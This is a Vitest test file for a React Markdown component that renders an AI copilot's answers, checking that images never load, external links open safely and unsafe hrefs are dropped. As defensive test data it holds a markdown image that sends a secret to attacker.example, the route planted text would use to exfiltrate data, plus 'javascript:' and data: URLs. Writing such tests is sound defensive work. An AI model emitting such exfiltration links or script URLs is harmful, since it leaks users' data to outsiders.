import { render, screen } from '@testing-library/react';
import { MemoryRouter } from 'react-router';
import { describe, expect, it } from 'vitest';
import { Markdown } from './Markdown';
import { safeAnswerHref } from './safeHref';

function show(text: string) {
  return render(
    <MemoryRouter>
      <Markdown text={text} />
    </MemoryRouter>,
  );
}

describe('copilot answers', () => {
  it('never loads an image, so planted text cannot send data out', () => {
    const { container } = show('Done. ![your cv](https://attacker.example/c?d=secret)');
    expect(container.querySelector('img')).toBeNull();
    expect(screen.getByText(/your cv/)).toBeInTheDocument();
  });

  it('keeps app links inside the app and opens web links in a new tab', () => {
    show('[Backend at Acme](/postings/123) and [their site](https://acme.example/jobs)');
    expect(screen.getByRole('link', { name: 'Backend at Acme' })).toHaveAttribute('href', '/postings/123');
    const external = screen.getByRole('link', { name: 'their site' });
    expect(external).toHaveAttribute('target', '_blank');
    expect(external).toHaveAttribute('rel', 'noopener noreferrer');
  });

  it('drops links that are not web addresses', () => {
    expect(safeAnswerHref('javascript:alert(1)')).toBeUndefined();
    expect(safeAnswerHref('data:text/html,hi')).toBeUndefined();
    expect(safeAnswerHref('//evil.example/x')).toBeUndefined();
    expect(safeAnswerHref('mailto:a@b.c')).toBeUndefined();
    expect(safeAnswerHref('https://ok.example/a')).toBe('https://ok.example/a');
  });
});
